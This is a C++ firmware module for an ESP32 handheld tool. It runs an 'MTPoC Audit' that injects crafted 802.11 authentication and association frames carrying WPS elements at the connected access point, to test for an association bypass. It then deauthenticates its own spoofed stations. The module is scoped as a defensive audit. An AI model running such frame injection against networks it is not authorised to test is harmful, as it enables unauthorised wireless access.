#include "mtpoc.h"

#ifndef LITE_VERSION

#include "core/display.h"
#include "core/mykeyboard.h"
#include "core/scrollableTextArea.h"
#include "core/utils.h"
#include "core/wifi/webInterface.h"
#include "core/wifi/wifi_common.h"
#include "esp_wifi.h"
#include "nvs_flash.h"
#include <Arduino.h>
#include <WiFi.h>
#include <globals.h>
#include <string.h>
#include <vector>

namespace {

constexpr uint8_t STA_BASE[6] = {0x02, 0x00, 0x00, 0x00, 0x01, 0x01};
constexpr size_t VARIANT_COUNT = 4;

const uint8_t RATES[] = {
    0x01, 0x08, 0x82, 0x84, 0x8b, 0x96, 0x0c, 0x12,
    0x18, 0x24, 0x32, 0x04, 0x30, 0x48, 0x60, 0x6c,
};

const uint8_t TAIL[] = {
    0x2d, 0x1a, 0xef, 0x09, 0x17, 0xff, 0xff, 0x00,
    0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
    0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
    0x00, 0x00, 0x00, 0x00, 0x7f, 0x08, 0x04, 0x00,
    0x08, 0x00, 0x00, 0x00, 0x00, 0x40, 0xdd, 0x07,
    0x00, 0x50, 0xf2, 0x02, 0x00, 0x01, 0x00,
};

const uint8_t WSC_SHORT[] = {
    0xdd, 0x0e, 0x00, 0x50, 0xf2, 0x04, 0x10, 0x4a,
    0x00, 0x01, 0x10, 0x10, 0x3a, 0x00, 0x01, 0x01,
};

const uint8_t RSN_PSK_PMF[] = {
    0x30, 0x14, 0x01, 0x00, 0x00, 0x0f, 0xac, 0x04,
    0x01, 0x00, 0x00, 0x0f, 0xac, 0x04, 0x01, 0x00,
    0x00, 0x0f, 0xac, 0x02, 0x80, 0x00,
};

const char *VARIANT_NAMES[VARIANT_COUNT] = {
    "A RSN+TAIL",
    "B RSN+TAIL+WSC",
    "C TAIL+WSC",
    "D TAIL",
};

struct TargetInfo {
    String ssid;
    uint8_t bssid[6] = {};
    int32_t channel = 0;
    int32_t rssi = 0;
    int authMode = 0;
};

struct RxState {
    volatile bool authSeen = false;
    volatile uint16_t authStatus = 0xffff;
    volatile bool assocSeen = false;
    volatile uint16_t assocStatus = 0xffff;
    volatile uint16_t assocAid = 0;
    volatile bool dropSeen = false;
    volatile uint16_t dropReason = 0xffff;
};

struct VariantResult {
    String label;
    bool txOk = false;
    bool authSeen = false;
    uint16_t authStatus = 0xffff;
    bool assocSeen = false;
    uint16_t assocStatus = 0xffff;
    uint16_t assocAid = 0;
    bool aborted = false;
};

RxState g_rx[VARIANT_COUNT];
uint8_t g_targetBssid[6] = {};

void appendLe16(std::vector<uint8_t> &frame, uint16_t value) {
    frame.push_back(value & 0xff);
    frame.push_back((value >> 8) & 0xff);
}

void appendBytes(std::vector<uint8_t> &frame, const uint8_t *data, size_t len) {
    frame.insert(frame.end(), data, data + len);
}

String macToString(const uint8_t *mac) {
    char buf[18];
    snprintf(buf, sizeof(buf), "%02X:%02X:%02X:%02X:%02X:%02X", mac[0], mac[1], mac[2], mac[3], mac[4], mac[5]);
    return String(buf);
}

std::vector<uint8_t> staAddress(size_t index) {
    std::vector<uint8_t> sta(STA_BASE, STA_BASE + sizeof(STA_BASE));
    sta[5] += index;
    return sta;
}

int staIndex(const uint8_t *addr) {
    if (memcmp(addr, STA_BASE, 5) != 0) return -1;
    int idx = addr[5] - STA_BASE[5];
    return idx >= 0 && idx < (int)VARIANT_COUNT ? idx : -1;
}

void rxCallback(void *buf, wifi_promiscuous_pkt_type_t type) {
    if (type != WIFI_PKT_MGMT || buf == nullptr) return;

    const wifi_promiscuous_pkt_t *pkt = static_cast<const wifi_promiscuous_pkt_t *>(buf);
    const uint8_t *frame = pkt->payload;
    uint16_t len = pkt->rx_ctrl.sig_len;
    if (len < 26 || memcmp(frame + 10, g_targetBssid, 6) != 0) return;

    int idx = staIndex(frame + 4);
    if (idx < 0) return;

    if (frame[0] == 0xb0 && len >= 30) {
        g_rx[idx].authStatus = frame[28] | (frame[29] << 8);
        g_rx[idx].authSeen = true;
    } else if (frame[0] == 0x10 && len >= 30) {
        g_rx[idx].assocStatus = frame[26] | (frame[27] << 8);
        g_rx[idx].assocAid = (frame[28] | (frame[29] << 8)) & 0x3fff;
        g_rx[idx].assocSeen = true;
    } else if (frame[0] == 0xc0 && len >= 26) {
        g_rx[idx].dropReason = frame[24] | (frame[25] << 8);
        g_rx[idx].dropSeen = true;
    }
}

void resetRx() {
    for (size_t i = 0; i < VARIANT_COUNT; i++) {
        g_rx[i].authSeen = false;
        g_rx[i].authStatus = 0xffff;
        g_rx[i].assocSeen = false;
        g_rx[i].assocStatus = 0xffff;
        g_rx[i].assocAid = 0;
        g_rx[i].dropSeen = false;
        g_rx[i].dropReason = 0xffff;
    }
}

std::vector<uint8_t> mgmtHeader(uint16_t frameControl, const std::vector<uint8_t> &sta, uint16_t sequence) {
    std::vector<uint8_t> frame;
    frame.reserve(96);
    appendLe16(frame, frameControl);
    appendLe16(frame, 0);
    appendBytes(frame, g_targetBssid, sizeof(g_targetBssid));
    appendBytes(frame, sta.data(), sta.size());
    appendBytes(frame, g_targetBssid, sizeof(g_targetBssid));
    appendLe16(frame, (sequence & 0x0fff) << 4);
    return frame;
}

std::vector<uint8_t> buildAuth(const std::vector<uint8_t> &sta) {
    std::vector<uint8_t> frame = mgmtHeader(0x00b0, sta, 1);
    appendLe16(frame, 0);
    appendLe16(frame, 1);
    appendLe16(frame, 0);
    return frame;
}

std::vector<uint8_t> buildAssoc(const std::vector<uint8_t> &sta, const String &ssid, size_t variant) {
    std::vector<uint8_t> frame = mgmtHeader(0x0000, sta, 2);
    appendLe16(frame, 0x1431);
    appendLe16(frame, 10);
    frame.push_back(0);
    frame.push_back((uint8_t)ssid.length());
    appendBytes(frame, reinterpret_cast<const uint8_t *>(ssid.c_str()), ssid.length());
    appendBytes(frame, RATES, sizeof(RATES));

    if (variant == 0 || variant == 1) appendBytes(frame, RSN_PSK_PMF, sizeof(RSN_PSK_PMF));
    appendBytes(frame, TAIL, sizeof(TAIL));
    if (variant == 1 || variant == 2) appendBytes(frame, WSC_SHORT, sizeof(WSC_SHORT));
    return frame;
}

std::vector<uint8_t> buildDeauth(const std::vector<uint8_t> &sta, uint16_t sequence) {
    std::vector<uint8_t> frame = mgmtHeader(0x00c0, sta, sequence);
    appendLe16(frame, 3);
    return frame;
}

bool sendFrame(const std::vector<uint8_t> &frame) {
    if (frame.size() < 24 || memcmp(frame.data() + 4, g_targetBssid, 6) != 0) return false;
    esp_err_t err = wifiRawTx(WIFI_IF_STA, frame.data(), frame.size());
    if (err != ESP_OK) Serial.printf("MTPoC raw TX failed: %d\n", err);
    return err == ESP_OK;
}

bool waitFor(volatile bool &flag, uint32_t timeoutMs, bool &aborted) {
    uint32_t start = millis();
    while (millis() - start < timeoutMs) {
        if (flag) return true;
        if (check(EscPress)) {
            aborted = true;
            return false;
        }
        vTaskDelay(pdMS_TO_TICKS(5));
    }
    return false;
}

bool findTarget(TargetInfo &target) {
    drawMainBorderWithTitle("MTPoC Audit");
    padprintln("Checking connected network...");
    if (!WiFi.isConnected() && !wifiConnectMenu(WIFI_STA)) return false;

    uint8_t *bssid = WiFi.BSSID();
    if (bssid == nullptr || WiFi.channel() <= 0) return false;

    target.ssid = WiFi.SSID();
    memcpy(target.bssid, bssid, sizeof(target.bssid));
    memcpy(g_targetBssid, target.bssid, sizeof(g_targetBssid));
    target.channel = WiFi.channel();
    target.rssi = WiFi.RSSI();
    target.authMode = 0;
    return true;
}

bool startRadio(uint8_t channel) {
    cleanlyStopWebUiForWiFiFeature();
    esp_wifi_set_promiscuous(false);
    esp_wifi_set_promiscuous_rx_cb(nullptr);
    wifiDisconnect();
    delay(100);

    ensureWifiPlatform();
    nvs_flash_init();
    wifi_init_config_t cfg = WIFI_INIT_CONFIG_DEFAULT();
    esp_err_t err = esp_wifi_init(&cfg);
    if (err != ESP_OK && err != ESP_ERR_WIFI_INIT_STATE) return false;

    esp_wifi_set_storage(WIFI_STORAGE_RAM);
    if (esp_wifi_set_mode(WIFI_MODE_STA) != ESP_OK) return false;
    err = esp_wifi_start();
    if (err != ESP_OK && err != ESP_ERR_WIFI_INIT_STATE) return false;

    wifi_promiscuous_filter_t filter = {};
    filter.filter_mask = WIFI_PROMIS_FILTER_MASK_MGMT;
    esp_wifi_set_promiscuous_filter(&filter);
    resetRx();
    esp_wifi_set_promiscuous_rx_cb(rxCallback);
    esp_wifi_set_promiscuous(true);
    return esp_wifi_set_channel(channel, WIFI_SECOND_CHAN_NONE) == ESP_OK;
}

void stopRadio() {
    esp_wifi_set_promiscuous(false);
    esp_wifi_set_promiscuous_rx_cb(nullptr);
    esp_wifi_stop();
    wifiDisconnect();
}

bool runVariant(size_t index, const TargetInfo &target, VariantResult &result) {
    result.label = VARIANT_NAMES[index];
    std::vector<uint8_t> sta = staAddress(index);

    g_rx[index].authSeen = false;
    g_rx[index].authStatus = 0xffff;
    g_rx[index].assocSeen = false;
    g_rx[index].assocStatus = 0xffff;
    g_rx[index].assocAid = 0;
    g_rx[index].dropSeen = false;
    g_rx[index].dropReason = 0xffff;

    result.txOk = sendFrame(buildAuth(sta));
    if (!result.txOk || !waitFor(g_rx[index].authSeen, 1000, result.aborted)) return !result.aborted;

    result.authSeen = true;
    result.authStatus = g_rx[index].authStatus;
    if (result.authStatus != 0) return true;

    result.txOk = sendFrame(buildAssoc(sta, target.ssid, index));
    if (!result.txOk || !waitFor(g_rx[index].assocSeen, 1500, result.aborted)) return !result.aborted;

    result.assocSeen = true;
    result.assocStatus = g_rx[index].assocStatus;
    result.assocAid = g_rx[index].assocAid;
    return true;
}

String statusText(bool seen, uint16_t status) {
    return seen ? String(status) : String("timeout");
}

void drawProgress(const TargetInfo &target, const std::vector<VariantResult> &results) {
    drawMainBorderWithTitle("MTPoC Audit");
    padprintln("SSID: " + target.ssid);
    padprintln("BSSID: " + macToString(target.bssid));
    padprintln("Channel: " + String(target.channel));
    padprintln("Scope: connected AP only");
    padprintln("");
    for (const VariantResult &result : results) {
        padprintln(
            result.label + " auth=" + statusText(result.authSeen, result.authStatus) +
            " assoc=" + statusText(result.assocSeen, result.assocStatus)
        );
    }
    padprintln("");
    padprintln("ESC aborts");
}

void cleanupStations() {
    for (size_t i = 0; i < VARIANT_COUNT; i++) sendFrame(buildDeauth(staAddress(i), 3 + i));
    delay(200);
}

String verdictFor(const std::vector<VariantResult> &results) {
    if (results.size() < VARIANT_COUNT) return "INCOMPLETE: audit stopped before all variants";

    bool accepted[VARIANT_COUNT] = {};
    for (const VariantResult &result : results) {
        size_t idx = &result - results.data();
        accepted[idx] = result.assocSeen && result.assocStatus == 0;
    }

    if (accepted[3]) return "INCONCLUSIVE: unprotected association was accepted";
    if (accepted[1] || accepted[2]) return "AFFECTED: WPS IE association bypass reproduced";
    return "NOT REPRODUCED: bypass variants were refused";
}

void showReport(const TargetInfo &target, const std::vector<VariantResult> &results) {
    String report = "Target: " + target.ssid + "\n";
    report += "BSSID: " + macToString(target.bssid) + "\n";
    report += "Channel: " + String(target.channel) + "  RSSI: " + String(target.rssi) + " dBm\n";
    report += "Scope: connected AP only\n\n";

    for (const VariantResult &result : results) {
        report += result.label + "\n";
        report += "  auth: " + statusText(result.authSeen, result.authStatus) + "\n";
        report += "  assoc: " + statusText(result.assocSeen, result.assocStatus);
        if (result.assocSeen && result.assocStatus == 0) report += "  AID=" + String(result.assocAid);
        report += "\n";
    }

    report += "\n" + verdictFor(results) + "\n\n";
    report += "Safe port: mtpoc PoC 01 only.\nNo crash, client-removal, zero-PMK, DHCP or EAPOL tests.\n";

    ScrollableTextArea area("MTPoC result");
    area.fromString(report);
    area.show();
}

void runAudit(const TargetInfo &target) {
    std::vector<VariantResult> results;
    drawProgress(target, results);

    if (!startRadio((uint8_t)target.channel)) {
        displayError("Wi-Fi radio start failed", true);
        return;
    }

    for (size_t i = 0; i < VARIANT_COUNT; i++) {
        VariantResult result;
        if (!runVariant(i, target, result)) break;
        results.push_back(result);
        drawProgress(target, results);
        if (result.aborted) break;
        delay(300);
    }

    cleanupStations();
    stopRadio();
    drawProgress(target, results);
    delay(500);
    showReport(target, results);
}

} // namespace

void mtpoc_menu() {
    returnToMenu = false;
    TargetInfo target;
    if (!findTarget(target)) {
        displayError("Connect to a Wi-Fi network first", true);
        return;
    }

    options.clear();
    options.push_back({"Run Safe Audit", [&]() { runAudit(target); }});
    options.push_back({"Refresh Target", [&]() { mtpoc_menu(); }});
    options.push_back({"Back", [&]() { returnToMenu = true; }});
    loopOptions(options, MENU_TYPE_SUBMENU, "MTPoC");
    options.clear();
}

#endif
